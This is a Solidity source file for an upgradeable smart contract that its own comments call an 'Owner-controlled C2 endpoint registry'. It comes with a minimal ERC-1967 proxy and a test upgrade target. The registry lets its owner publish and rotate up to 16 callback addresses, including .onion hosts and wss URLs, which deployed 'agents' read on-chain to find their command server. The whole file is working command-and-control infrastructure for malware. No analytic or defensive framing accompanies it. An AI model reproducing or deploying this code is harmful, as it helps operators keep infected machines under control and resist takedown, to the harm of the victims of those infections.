// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

library ERC1967Slot {
    bytes32 internal constant IMPLEMENTATION = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;
    bytes32 internal constant PROXY_UUID = 0x52d1902d37057f7f0dc911b97b0e8a0d21bf6ad3f6a3bd0b6bd0a5c1ee0e2b0d;

    function getImpl() internal view returns (address a) {
        assembly {
            a := sload(IMPLEMENTATION)
        }
    }

    function setImpl(address n) internal {
        assembly {
            sstore(IMPLEMENTATION, n)
        }
    }
}

/// @title DomainRegistry
/// @notice Owner-controlled C2 endpoint registry.
///         v1 agents read `domain` / `enabled` via eth_call and rewrite the host of their
///         embedded `wss://` URL. v2 agents additionally read `endpoints` (up to 16 full
///         callback addresses such as "xyz.onion:4444" or "wss://host/ws?k=..") and rotate
///         through them; `domain` is kept in sync with the host of `endpoints[0]` so v1
///         agents keep following the first endpoint.
///         Deploy directly (constructor) or behind DomainRegistryProxy (initialize + UUPS).
contract DomainRegistry {
    address public owner;
    string public domain;
    bool public enabled;
    uint256 public version;
    uint256 public updatedAt;
    string[] private _endpoints; // v2
    uint8 private _initialized; // v2: 1 = constructor or initialize already ran
    uint256[40] private __gap; // v2: reserve slots for future upgrades

    event DomainUpdated(string domain, bool enabled, uint256 version, uint256 updatedAt);
    event EndpointsUpdated(string[] endpoints, uint256 version);
    event Upgraded(address indexed implementation);
    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);

    modifier onlyOwner() {
        require(msg.sender == owner, "not owner");
        _;
    }

    modifier initializer() {
        require(_initialized == 0, "initialized");
        _initialized = 1;
        _;
    }

    /// Calls made directly on the implementation (slot == 0) revert.
    modifier onlyProxy() {
        require(ERC1967Slot.getImpl() != address(0), "not proxy");
        _;
    }

    constructor(string memory initialDomain, bool initialEnabled) {
        _initialized = 1;
        _init(initialDomain, initialEnabled);
    }

    /// @notice Used when deployed behind DomainRegistryProxy.
    function initialize(string memory initialDomain, bool initialEnabled, string[] memory initialEndpoints) external initializer {
        _init(initialDomain, initialEnabled);
        _setEndpoints(initialEndpoints);
    }

    function _init(string memory initialDomain, bool initialEnabled) internal {
        require(bytes(initialDomain).length == 0 || _isValidHost(initialDomain), "invalid host");
        owner = msg.sender;
        domain = initialDomain;
        enabled = initialEnabled;
        version = 1;
        updatedAt = block.timestamp;
        emit DomainUpdated(initialDomain, initialEnabled, 1, block.timestamp);
    }

    function setDomain(string calldata newDomain) external onlyOwner {
        require(_isValidHost(newDomain), "invalid host");
        domain = newDomain;
        version += 1;
        updatedAt = block.timestamp;
        emit DomainUpdated(newDomain, enabled, version, updatedAt);
    }

    function setEnabled(bool newEnabled) external onlyOwner {
        enabled = newEnabled;
        version += 1;
        updatedAt = block.timestamp;
        emit DomainUpdated(domain, newEnabled, version, updatedAt);
    }

    function setConfig(string calldata newDomain, bool newEnabled) external onlyOwner {
        require(_isValidHost(newDomain), "invalid host");
        domain = newDomain;
        enabled = newEnabled;
        version += 1;
        updatedAt = block.timestamp;
        emit DomainUpdated(newDomain, newEnabled, version, updatedAt);
    }

    function getConfig() external view returns (string memory, bool, uint256, uint256) {
        return (domain, enabled, version, updatedAt);
    }

    // ------------------------------------------------------------------ v2

    function endpoints() external view returns (string[] memory) {
        return _endpoints;
    }

    function endpointCount() external view returns (uint256) {
        return _endpoints.length;
    }

    function setEndpoints(string[] memory newEndpoints) external onlyOwner {
        _setEndpoints(newEndpoints);
        version += 1;
        updatedAt = block.timestamp;
        emit EndpointsUpdated(_endpoints, version);
    }

    function getConfigV2() external view returns (string[] memory, string memory, bool, uint256, uint256) {
        return (_endpoints, domain, enabled, version, updatedAt);
    }

    function _setEndpoints(string[] memory eps) internal {
        require(eps.length <= 16, "too many endpoints");
        for (uint256 i = 0; i < eps.length; i++) {
            require(_isValidEndpoint(eps[i]), "invalid endpoint");
        }
        delete _endpoints;
        for (uint256 i = 0; i < eps.length; i++) {
            _endpoints.push(eps[i]);
        }
        if (eps.length > 0) {
            string memory h = _hostOf(eps[0]);
            if (_isValidHost(h)) {
                domain = h; // legacy agents follow the first endpoint
            }
        }
    }

    /// @notice UUPS upgrade; only meaningful when called through the proxy.
    function upgradeTo(address newImplementation) external onlyOwner onlyProxy {
        require(newImplementation.code.length > 0, "no code");
        require(ERC1967Slot.getImpl() != newImplementation, "same implementation");
        ERC1967Slot.setImpl(newImplementation);
        emit Upgraded(newImplementation);
    }

    function proxiableUUID() external pure returns (bytes32) {
        return ERC1967Slot.PROXY_UUID;
    }

    /// "host:port" or "scheme://host[:port][/path][?query]": printable ASCII, no
    /// whitespace, 3..253 bytes and at least one ':' or '/'.
    function _isValidEndpoint(string memory s) internal pure returns (bool) {
        bytes memory b = bytes(s);
        if (b.length < 3 || b.length > 253) return false;
        bool hasSep = false;
        for (uint256 i = 0; i < b.length; i++) {
            uint8 c = uint8(b[i]);
            if (c < 0x21 || c > 0x7e) return false;
            if (c == 0x3a || c == 0x2f) hasSep = true; // ':' '/'
        }
        return hasSep;
    }

    function _hostOf(string memory s) internal pure returns (string memory) {
        bytes memory b = bytes(s);
        uint256 start = 0;
        for (uint256 i = 0; i + 2 < b.length; i++) {
            if (b[i] == ':' && b[i + 1] == '/' && b[i + 2] == '/') {
                start = i + 3;
                break;
            }
        }
        uint256 end = b.length;
        for (uint256 i = start; i < b.length; i++) {
            uint8 c = uint8(b[i]);
            if (c == 0x3a || c == 0x2f || c == 0x3f) {
                end = i;
                break;
            }
        }
        bytes memory h = new bytes(end - start);
        for (uint256 i = start; i < end; i++) h[i - start] = b[i];
        return string(h);
    }

    function transferOwnership(address newOwner) external onlyOwner {
        require(newOwner != address(0), "zero owner");
        emit OwnershipTransferred(owner, newOwner);
        owner = newOwner;
    }

    /// Host-only validation: printable ASCII, no scheme/path/port/space,
    /// no leading/trailing dot or hyphen, max 253 bytes.
    function _isValidHost(string memory host) internal pure returns (bool) {
        bytes memory b = bytes(host);
        if (b.length == 0 || b.length > 253) return false;
        if (b[0] == bytes1(0x2e) || b[b.length - 1] == bytes1(0x2e)) return false;
        if (b[0] == bytes1(0x2d) || b[b.length - 1] == bytes1(0x2d)) return false;

        for (uint256 i = 0; i < b.length; i++) {
            uint8 c = uint8(b[i]);
            if (c < 0x21 || c > 0x7e) return false;
            if (c == 0x2f || c == 0x3a || c == 0x5c) return false; // / : \
            if (c == 0x20 || c == 0x09 || c == 0x0a || c == 0x0d) return false;
        }
        return true;
    }
}

/// @title DomainRegistryProxy
/// @notice Minimal ERC-1967 proxy. Every call is delegated to the current implementation;
///         upgrades go through DomainRegistry.upgradeTo (delegatecalled, so the slot write
///         lands on the proxy).
contract DomainRegistryProxy {
    bytes32 internal constant IMPLEMENTATION = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;

    constructor(address impl_, bytes memory initData) payable {
        require(impl_.code.length > 0, "no code");
        assembly {
            sstore(IMPLEMENTATION, impl_)
        }
        (bool ok, bytes memory ret) = impl_.delegatecall(initData);
        if (!ok) {
            assembly {
                revert(add(ret, 32), mload(ret))
            }
        }
    }

    fallback() external payable {
        address a;
        assembly {
            a := sload(IMPLEMENTATION)
        }
        (bool ok, bytes memory ret) = a.delegatecall(msg.data);
        assembly {
            returndatacopy(0, 0, returndatasize())
            switch ok
            case 0 {
                revert(0, returndatasize())
            }
            default {
                return(0, returndatasize())
            }
        }
    }

    receive() external payable {}
}

/// @dev Test-only upgrade target with the same storage layout as DomainRegistry plus ping().
contract DomainRegistryV2ForTest {
    address public owner;
    string public domain;
    bool public enabled;
    uint256 public version;
    uint256 public updatedAt;
    string[] private _endpoints;
    uint8 private _initialized;
    uint256[40] private __gap;

    function endpoints() external view returns (string[] memory) {
        return _endpoints;
    }

    function ping() external pure returns (uint256) {
        return 42;
    }

    function proxiableUUID() external pure returns (bytes32) {
        return 0x52d1902d37057f7f0dc911b97b0e8a0d21bf6ad3f6a3bd0b6bd0a5c1ee0e2b0d;
    }
}
